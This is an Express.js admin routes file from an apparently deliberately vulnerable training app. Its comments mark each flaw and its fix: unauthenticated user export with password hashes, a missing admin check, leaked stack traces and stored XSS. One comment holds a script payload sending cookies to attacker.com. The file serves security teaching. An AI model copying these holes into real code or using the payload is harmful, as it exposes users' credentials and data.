/**
 * Admin Routes
 * [VULN] Broken Access Control: Some endpoints missing auth middleware
 * [VULN] Sensitive Data Exposure: Full user data including password hashes
 */

const express = require('express');
const router = express.Router();
const db = require('../database/db');
const { authenticateToken, requireAdmin } = require('../middleware/auth');

/**
 * GET /api/admin/users
 *
 * [VULN-03] BROKEN ACCESS CONTROL: Missing authentication middleware
 * This endpoint has NO auth check - any unauthenticated request works
 *
 * Burp Demo:
 *   Remove Authorization header entirely
 *   GET /api/admin/users -> Returns all user data including password hashes!
 */
router.get('/users', (req, res) => {
  // =============================================
  // [VULN] BROKEN ACCESS CONTROL: No authenticateToken middleware
  // SECURE: Add authenticateToken and requireAdmin middleware
  // router.get('/users', authenticateToken, requireAdmin, (req, res) => {
  // =============================================
  try {
    // [VULN] Returns ALL user fields including password hash
    const users = db.prepare(`
      SELECT id, email, password, name, role, phone, avatar, created_at, reset_token, is_active
      FROM users
      ORDER BY created_at DESC
    `).all();

    res.json({
      users,
      total: users.length,
      // [VULN] Leaks internal system info
      exported_at: new Date().toISOString(),
      exported_by: 'system'
    });
  } catch (err) {
    res.status(500).json({ error: err.message, stack: err.stack });
  }
});

/**
 * GET /api/admin/orders
 *
 * [VULN-03] BROKEN ACCESS CONTROL: Role check missing - only checks token, not admin role
 * A regular user with a valid JWT can access this by just sending their token
 *
 * Burp Demo:
 *   Login as regular user
 *   GET /api/admin/orders with user's JWT -> Gets all orders!
 */
router.get('/orders', authenticateToken, (req, res) => {
  // =============================================
  // [VULN] BROKEN ACCESS CONTROL: authenticateToken present but requireAdmin missing
  // SECURE: Add requireAdmin middleware after authenticateToken
  // =============================================
  try {
    const orders = db.prepare(`
      SELECT o.*, u.email as customer_email, u.name as customer_name, u.phone
      FROM orders o
      JOIN users u ON o.user_id = u.id
      ORDER BY o.created_at DESC
    `).all();

    orders.forEach(o => {
      try { o.shipping_address = JSON.parse(o.shipping_address); } catch {}
    });

    res.json({ orders, total: orders.length });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

/**
 * GET /api/admin/reviews
 * Admin review moderation panel
 * [VULN-04] STORED XSS: Unapproved reviews (with XSS payloads) served raw
 *
 * Burp Demo:
 *   POST /api/reviews with comment: <script>fetch('http://attacker.com/?c='+document.cookie)</script>
 *   GET /api/admin/reviews -> XSS payload served to admin
 */
router.get('/reviews', authenticateToken, requireAdmin, (req, res) => {
  try {
    // =============================================
    // [VULN] STORED XSS: Review content served without sanitization
    // SECURE: Sanitize HTML content before storing AND before serving
    // Use DOMPurify server-side or sanitize-html library
    // =============================================
    const reviews = db.prepare(`
      SELECT r.*, u.name as user_name, u.email as user_email, p.name as product_name
      FROM reviews r
      JOIN users u ON r.user_id = u.id
      JOIN products p ON r.product_id = p.id
      ORDER BY r.created_at DESC
    `).all();

    res.json({ reviews, total: reviews.length });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

/**
 * GET /api/admin/stats
 * Dashboard statistics - properly protected
 */
router.get('/stats', authenticateToken, requireAdmin, (req, res) => {
  try {
    const stats = {
      users: db.prepare('SELECT COUNT(*) as count FROM users').get().count,
      orders: db.prepare('SELECT COUNT(*) as count FROM orders').get().count,
      products: db.prepare('SELECT COUNT(*) as count FROM products').get().count,
      revenue: db.prepare("SELECT SUM(total) as total FROM orders WHERE payment_status = 'paid'").get().total || 0,
      pending_orders: db.prepare("SELECT COUNT(*) as count FROM orders WHERE status = 'pending'").get().count,
      pending_reviews: db.prepare("SELECT COUNT(*) as count FROM reviews WHERE is_approved = 0").get().count
    };

    res.json(stats);
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

/**
 * PUT /api/admin/users/:id/role
 * Update user role - properly protected
 */
router.put('/users/:id/role', authenticateToken, requireAdmin, (req, res) => {
  const { role } = req.body;
  if (!['user', 'admin'].includes(role)) {
    return res.status(400).json({ error: 'Invalid role' });
  }

  try {
    db.prepare('UPDATE users SET role = ? WHERE id = ?').run(role, req.params.id);
    res.json({ message: 'Role updated successfully' });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

/**
 * PUT /api/admin/reviews/:id/approve
 */
router.put('/reviews/:id/approve', authenticateToken, requireAdmin, (req, res) => {
  try {
    db.prepare('UPDATE reviews SET is_approved = 1 WHERE id = ?').run(req.params.id);
    res.json({ message: 'Review approved' });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

/**
 * DELETE /api/admin/reviews/:id
 */
router.delete('/reviews/:id', authenticateToken, requireAdmin, (req, res) => {
  try {
    db.prepare('DELETE FROM reviews WHERE id = ?').run(req.params.id);
    res.json({ message: 'Review deleted' });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

module.exports = router;
